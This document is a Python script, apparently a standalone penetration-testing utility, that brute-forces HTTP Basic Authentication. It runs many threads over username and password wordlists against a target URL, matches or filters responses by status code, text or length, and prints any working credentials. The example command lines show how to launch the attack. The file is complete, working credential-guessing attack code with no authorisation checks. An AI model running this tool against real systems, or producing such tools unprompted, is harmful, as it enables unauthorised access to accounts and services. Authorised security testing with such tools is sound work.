#!/usr/bin/env python3
"""
HTTP Basic Auth Brute Force Tool
A multi-threaded brute force tool for testing HTTP Basic Authentication
"""

import argparse
import requests
from requests.auth import HTTPBasicAuth
import threading
from queue import Queue
import sys
from colorama import Fore, Style, init
from urllib.parse import urlparse

# Initialize colorama
init(autoreset=True)

class BasicAuthBruteForcer:
    def __init__(self, target_url, usernames, passwords, threads=50, 
                 match_code=None, match_string=None, match_length=None,
                 filter_code=None, filter_string=None, filter_length=None):
        self.target_url = target_url
        self.usernames = usernames
        self.passwords = passwords
        self.threads = threads
        self.match_code = match_code
        self.match_string = match_string
        self.match_length = match_length
        self.filter_code = filter_code
        self.filter_string = filter_string
        self.filter_length = filter_length
        
        self.queue = Queue()
        self.found = []
        self.lock = threading.Lock()
        self.total_attempts = 0
        self.current_attempts = 0
        
    def load_file(self, filepath):
        """Load lines from a file"""
        try:
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                return [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            print(f"{Fore.RED}[!] File not found: {filepath}{Style.RESET_ALL}")
            sys.exit(1)
        except Exception as e:
            print(f"{Fore.RED}[!] Error reading file {filepath}: {e}{Style.RESET_ALL}")
            sys.exit(1)
    
    def prepare_credentials(self, username_input, password_input):
        """Prepare username and password lists"""
        # Handle username input
        if username_input.startswith('@'):
            # It's a file
            self.usernames = self.load_file(username_input[1:])
        else:
            # It's a single username
            self.usernames = [username_input]
        
        # Handle password input
        if password_input.startswith('@'):
            # It's a file
            self.passwords = self.load_file(password_input[1:])
        else:
            # It's a single password
            self.passwords = [password_input]
        
        print(f"{Fore.CYAN}[*] Loaded {len(self.usernames)} username(s) and {len(self.passwords)} password(s){Style.RESET_ALL}")
        self.total_attempts = len(self.usernames) * len(self.passwords)
        print(f"{Fore.CYAN}[*] Total combinations to try: {self.total_attempts}{Style.RESET_ALL}")
    
    def test_credential(self, username, password):
        """Test a single credential pair"""
        try:
            response = requests.get(
                self.target_url,
                auth=HTTPBasicAuth(username, password),
                timeout=10,
                allow_redirects=False
            )
            
            status_code = response.status_code
            response_text = response.text
            response_length = len(response_text)
            
            # Update attempt counter
            with self.lock:
                self.current_attempts += 1
                if self.current_attempts % 100 == 0 or self.current_attempts == self.total_attempts:
                    print(f"{Fore.YELLOW}[*] Progress: {self.current_attempts}/{self.total_attempts}{Style.RESET_ALL}")
            
            # Apply filters
            if self.filter_code and status_code == self.filter_code:
                return False
            
            if self.filter_string and self.filter_string in response_text:
                return False
            
            if self.filter_length and response_length == self.filter_length:
                return False
            
            # Apply matches
            match_found = True
            
            if self.match_code and status_code != self.match_code:
                match_found = False
            
            if self.match_string and self.match_string not in response_text:
                match_found = False
            
            if self.match_length and response_length != self.match_length:
                match_found = False
            
            # If no specific match criteria, consider success codes as matches
            if not self.match_code and not self.match_string and not self.match_length:
                if status_code in [200, 301, 302, 303, 307, 308]:
                    match_found = True
                else:
                    match_found = False
            
            if match_found:
                result = {
                    'username': username,
                    'password': password,
                    'status_code': status_code,
                    'length': response_length
                }
                with self.lock:
                    self.found.append(result)
                    print(f"\n{Fore.GREEN}[+] FOUND! Username: {username} | Password: {password} | "
                          f"Status: {status_code} | Length: {response_length}{Style.RESET_ALL}\n")
                return True
            
            return False
            
        except requests.exceptions.Timeout:
            print(f"{Fore.RED}[!] Timeout for {username}:{password}{Style.RESET_ALL}")
            return False
        except requests.exceptions.ConnectionError:
            print(f"{Fore.RED}[!] Connection error for {username}:{password}{Style.RESET_ALL}")
            return False
        except Exception as e:
            print(f"{Fore.RED}[!] Error testing {username}:{password} - {e}{Style.RESET_ALL}")
            return False
    
    def worker(self):
        """Worker thread function"""
        while True:
            item = self.queue.get()
            if item is None:
                break
            
            username, password = item
            self.test_credential(username, password)
            self.queue.task_done()
    
    def run(self):
        """Run the brute force attack"""
        print(f"{Fore.CYAN}[*] Starting brute force attack on {self.target_url}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] Using {self.threads} threads{Style.RESET_ALL}")
        
        # Add all credential combinations to queue
        for username in self.usernames:
            for password in self.passwords:
                self.queue.put((username, password))
        
        # Start worker threads
        threads = []
        for _ in range(self.threads):
            t = threading.Thread(target=self.worker)
            t.start()
            threads.append(t)
        
        # Wait for all tasks to complete
        self.queue.join()
        
        # Stop workers
        for _ in range(self.threads):
            self.queue.put(None)
        for t in threads:
            t.join()
        
        # Print results
        print(f"\n{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] Brute force completed!{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] Total attempts: {self.total_attempts}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] Valid credentials found: {len(self.found)}{Style.RESET_ALL}")
        
        if self.found:
            print(f"\n{Fore.GREEN}[+] Valid Credentials:{Style.RESET_ALL}")
            for cred in self.found:
                print(f"{Fore.GREEN}    Username: {cred['username']} | Password: {cred['password']} | "
                      f"Status: {cred['status_code']} | Length: {cred['length']}{Style.RESET_ALL}")
        else:
            print(f"{Fore.YELLOW}[!] No valid credentials found{Style.RESET_ALL}")
        
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}\n")


def validate_url(url):
    """Validate URL format"""
    try:
        result = urlparse(url)
        return all([result.scheme, result.netloc])
    except:
        return False


def main():
    parser = argparse.ArgumentParser(
        description='HTTP Basic Auth Brute Force Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Single username and password file
  python3 http_basic_auth_bruteforce.py -t http://example.com -u admin -p @passwords.txt
  
  # Username file and password file
  python3 http_basic_auth_bruteforce.py -t http://example.com -u @users.txt -p @passwords.txt
  
  # With status code match
  python3 http_basic_auth_bruteforce.py -t http://example.com -u @users.txt -p @passwords.txt -mc 200
  
  # With response text match
  python3 http_basic_auth_bruteforce.py -t http://example.com -u admin -p @passwords.txt -ms "Welcome"
  
  # With filters
  python3 http_basic_auth_bruteforce.py -t http://example.com -u @users.txt -p @passwords.txt -fc 401 -fs "Unauthorized"
  
  # Custom threads
  python3 http_basic_auth_bruteforce.py -t http://example.com -u @users.txt -p @passwords.txt -thread 100

Note: Prefix filenames with @ to indicate a file (e.g., @passwords.txt)
        '''
    )
    
    parser.add_argument('-t', '--target', required=True, help='Target URL')
    parser.add_argument('-u', '--username', required=True, 
                       help='Username or file of usernames (prefix with @)')
    parser.add_argument('-p', '--password', required=True, 
                       help='Password or file of passwords (prefix with @)')
    parser.add_argument('-mc', '--match-code', type=int, 
                       help='Match HTTP status code')
    parser.add_argument('-ms', '--match-string', 
                       help='Match response text')
    parser.add_argument('-ml', '--match-length', type=int, 
                       help='Match response length')
    parser.add_argument('-fc', '--filter-code', type=int, 
                       help='Filter out HTTP status code')
    parser.add_argument('-fs', '--filter-string', 
                       help='Filter out response text')
    parser.add_argument('-fl', '--filter-length', type=int, 
                       help='Filter out response length')
    parser.add_argument('-thread', '--threads', type=int, default=50, 
                       help='Number of threads (default: 50)')
    
    args = parser.parse_args()
    
    # Validate target URL
    if not validate_url(args.target):
        print(f"{Fore.RED}[!] Invalid URL format: {args.target}{Style.RESET_ALL}")
        sys.exit(1)
    
    # Validate threads
    if args.threads < 1 or args.threads > 200:
        print(f"{Fore.RED}[!] Thread count must be between 1 and 200{Style.RESET_ALL}")
        sys.exit(1)
    
    # Print banner
    print(f"\n{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}  HTTP Basic Auth Brute Force Tool{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}\n")
    
    # Create brute forcer instance
    bruteforcer = BasicAuthBruteForcer(
        target_url=args.target,
        usernames=None,
        passwords=None,
        threads=args.threads,
        match_code=args.match_code,
        match_string=args.match_string,
        match_length=args.match_length,
        filter_code=args.filter_code,
        filter_string=args.filter_string,
        filter_length=args.filter_length
    )
    
    # Prepare credentials
    bruteforcer.prepare_credentials(args.username, args.password)
    
    # Run brute force
    try:
        bruteforcer.run()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Brute force interrupted by user{Style.RESET_ALL}")
        sys.exit(0)


if __name__ == '__main__':
    main()
